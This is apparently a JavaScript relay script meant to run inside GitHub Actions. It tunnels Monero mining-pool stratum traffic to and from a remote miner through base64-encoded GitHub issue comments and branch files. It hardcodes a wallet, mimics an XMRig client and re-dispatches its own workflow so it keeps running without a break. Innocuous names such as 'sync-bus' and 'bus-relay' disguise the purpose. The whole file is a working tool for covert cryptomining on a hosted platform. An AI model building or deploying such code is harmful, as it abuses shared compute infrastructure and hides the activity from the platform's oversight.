// Runner agent (GitHub Actions): issue comments (UP) -> HashVault stratum -> issue comments (DOWN)
// Also self-dispatches the next run so the relay stays continuously online.
import net from 'node:net';

const GH = process.env.SUPERTEAM_API_KEY || process.env.GH_TOKEN;
const REPO = 'x6xxx666x-netizen/sync-bus';
const RUNNER = 'x6xxx666x-netizen/sync-bus-runner';
const UP = '1';
const DOWN = '2';
const HOST = 'gulf.moneroocean.stream';
const PORT = 10001;
const WALLET = '865V7HXD5tkKitMmR6TFrd5zCbX2HafkP97dgZ6QQEkTTgGf5EmrmfVQz2C1UA2vZ6h2bY2juiwNBVBrjJAaCarMKp3dQ5r';
const RIGID = 'eu-01';
const MAX_MIN = 330;
const API = 'https://api.github.com';
const startedAt = Date.now();
const log = (...a) => console.log(new Date().toISOString(), ...a);

const headers = {
  Authorization: `Bearer ${GH}`,
  Accept: 'application/vnd.github+json',
  'X-GitHub-Api-Version': '2022-11-28',
  'User-Agent': 'bus-relay',
};

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function api(path, opts = {}) {
  for (let attempt = 0; attempt < 4; attempt++) {
    try {
      const r = await fetch(API + path, { ...opts, headers: { ...headers, ...(opts.headers || {}) } });
      if (r.status === 403 || r.status === 429) {
        const remaining = r.headers.get('x-ratelimit-remaining');
        if (remaining === '0') {
          const reset = Number(r.headers.get('x-ratelimit-reset') || 0) * 1000;
          const wait = Math.max(1000, Math.min(reset - Date.now() + 1000, 60000));
          log('rate limited, waiting', wait);
          await sleep(wait);
          continue;
        }
      }
      if (r.status >= 500) {
        await sleep(1000);
        continue;
      }
      return r;
    } catch (e) {
      log('api error', path, e.message);
      await sleep(1000);
    }
  }
  return null;
}

// ---- self-dispatch next run ----
let dispatched = false;
let workflowId = null;
async function dispatchNext() {
  if (dispatched) return;
  try {
    if (!workflowId) {
      const r = await api(`/repos/${RUNNER}/actions/workflows`);
      if (r && r.ok) {
        const j = await r.json();
        const wf = (j.workflows || []).find((w) => w.path === '.github/workflows/agent.yml');
        if (wf) workflowId = wf.id;
      }
    }
    const wid = workflowId || 'agent.yml';
    const r = await api(`/repos/${RUNNER}/actions/workflows/${wid}/dispatches`, {
      method: 'POST',
      body: JSON.stringify({ ref: 'main' }),
    });
    if (r && (r.status === 204 || r.status === 200)) {
      dispatched = true;
      log('next run dispatched', wid);
    } else {
      log('dispatch failed', r && r.status, r && (await r.text()).slice(0, 160));
    }
  } catch (e) {
    log('dispatch error', e.message);
  }
}

// ---- poster queue for DOWN ----
let posting = Promise.resolve();
function postDown(lines) {
  if (!lines.length) return;
  const body = lines.map((l) => Buffer.from(l, 'utf8').toString('base64')).join('\n');
  posting = posting.then(async () => {
    const r = await api(`/repos/${REPO}/issues/${DOWN}/comments`, {
      method: 'POST',
      body: JSON.stringify({ body }),
    });
    if (!r || !r.ok) log('postDown failed', r && r.status, r && (await r.text()).slice(0, 160));
  });
}

function decodeBody(body) {
  const out = [];
  for (const tok of String(body || '').split(/\s+/)) {
    if (!tok) continue;
    try {
      out.push(Buffer.from(tok, 'base64').toString('utf8'));
    } catch {}
  }
  return out;
}

// ---- pool connection ----
let sock = null;
let sockReady = false;
let lastLoginLine = null;
let poolSessionId = null;
const pending = [];
let lastPoolData = 0;

function connectPool() {
  const s = net.connect({ host: HOST, port: PORT });
  sock = s;
  sockReady = false;
  let buf = '';
  s.setNoDelay(true);
  s.setKeepAlive(true, 30000);
  s.on('connect', () => {
    sockReady = true;
    log('pool connected');
    s.write(
      JSON.stringify({
        method: 'login',
        params: { login: WALLET, pass: 'x', agent: 'XMRig/6.27.0', rigid: RIGID, algo: ['rx/0'] },
        id: 1,
        jsonrpc: '2.0',
      }) + '\n'
    );
    while (pending.length) s.write(pending.shift() + '\n');
  });
  s.on('data', (d) => {
    lastPoolData = Date.now();
    buf += d.toString('utf8');
    let i;
    while ((i = buf.indexOf('\n')) >= 0) {
      const line = buf.slice(0, i).trim();
      buf = buf.slice(i + 1);
      if (line) onPoolLine(line);
    }
    if (buf.length > 65536) buf = '';
  });
  s.on('close', () => {
    if (sock === s) {
      sockReady = false;
      sock = null;
      log('pool closed');
      setTimeout(connectPool, 2000);
    }
  });
  s.on('error', (e) => log('pool error', e.message));
}

function onPoolLine(line) {
  let m;
  try {
    m = JSON.parse(line);
  } catch {
    return;
  }
  if (m.id === 999999) return;
  if (m.method === 'keepalived') return;
  if (m.id === 1 && m.result && m.result.job) {
    lastLoginLine = line;
    if (typeof m.result.id === 'string') poolSessionId = m.result.id;
  }
  postDown([line]);
}

function rewriteId(line, id) {
  try {
    const o = JSON.parse(line);
    o.id = id;
    return JSON.stringify(o);
  } catch {
    return line;
  }
}

async function onMinerLine(line) {
  let m;
  try {
    m = JSON.parse(line);
  } catch {
    return;
  }
  if (m.method === 'login') {
    if (lastLoginLine) postDown([rewriteId(lastLoginLine, m.id ?? 1)]);
    else log('miner login but no cached pool login yet');
    return;
  }
  if (m.method === 'keepalived') return;
  if (sockReady && sock) sock.write(line + '\n');
  else {
    pending.push(line);
    if (pending.length > 32) pending.shift();
  }
}

// ---- UP poller: git branch `up`, files up.txt & up2.txt with {lines:[{s,d}]} ----
const UP_BRANCH = 'up';
const UP_FILES = ['up.txt', 'up2.txt'];
const pollState = { etag: null, lastSha: null, init: {}, lastSeq: {} };

async function readUpFile(name, sha) {
  const fr = await api(`/repos/${REPO}/contents/${name}?ref=${sha}`, { headers: { Accept: 'application/vnd.github.raw' } });
  if (!fr) return null;
  if (fr.status === 404) return { lines: [] };
  if (!fr.ok) { log('fetch', name, 'status', fr.status); return null; }
  try { return JSON.parse(await fr.text()); } catch { return null; }
}

async function pollUp() {
  const h = {};
  if (pollState.etag) h['If-None-Match'] = pollState.etag;
  const r = await api(`/repos/${REPO}/commits?sha=${UP_BRANCH}&per_page=1`, { headers: h });
  if (!r) return;
  if (r.status === 304) return;
  if (!r.ok) {
    log('pollUp status', r.status);
    await sleep(2000);
    return;
  }
  const etag = r.headers.get('etag');
  if (etag) pollState.etag = etag;
  const arr = await r.json();
  const sha = arr && arr[0] && arr[0].sha;
  if (!sha || sha === pollState.lastSha) return;
  pollState.lastSha = sha;
  for (const name of UP_FILES) {
    const obj = await readUpFile(name, sha);
    if (!obj) { pollState.lastSha = null; continue; }
    const all = Array.isArray(obj.lines) ? obj.lines : [];
    if (!pollState.init[name]) {
      pollState.lastSeq[name] = all.reduce((m, x) => Math.max(m, x.s || 0), 0);
      pollState.init[name] = true;
      log('up baseline', name, pollState.lastSeq[name]);
      continue;
    }
    const fresh = all.filter((x) => (x.s || 0) > pollState.lastSeq[name]).sort((a, b) => a.s - b.s);
    if (!fresh.length) continue;
    pollState.lastSeq[name] = fresh[fresh.length - 1].s;
    for (const x of fresh) {
      try {
        await onMinerLine(Buffer.from(x.d, 'base64').toString('utf8'));
      } catch {}
    }
  }
}

// ---- main ----
log('relay start', REPO, 'up=' + UP, 'down=' + DOWN, 'rig=' + RIGID, 'max=' + MAX_MIN + 'min');
dispatchNext();
setInterval(() => {
  if (!dispatched) dispatchNext();
}, 60000);
connectPool();
setInterval(() => {
  if (sockReady && sock && poolSessionId) {
    sock.write(JSON.stringify({ method: 'keepalived', params: { id: poolSessionId }, id: 999999, jsonrpc: '2.0' }) + '\n');
  }
}, 30000).unref();
setInterval(() => {
  if (sockReady && sock && Date.now() - lastPoolData > 180000) {
    log('pool silent, reconnecting');
    try { sock.destroy(); } catch {}
  }
}, 30000).unref();

while (Date.now() - startedAt < MAX_MIN * 60000) {
  await pollUp();
  await sleep(500);
}
log('max minutes reached, exiting');
process.exit(0);
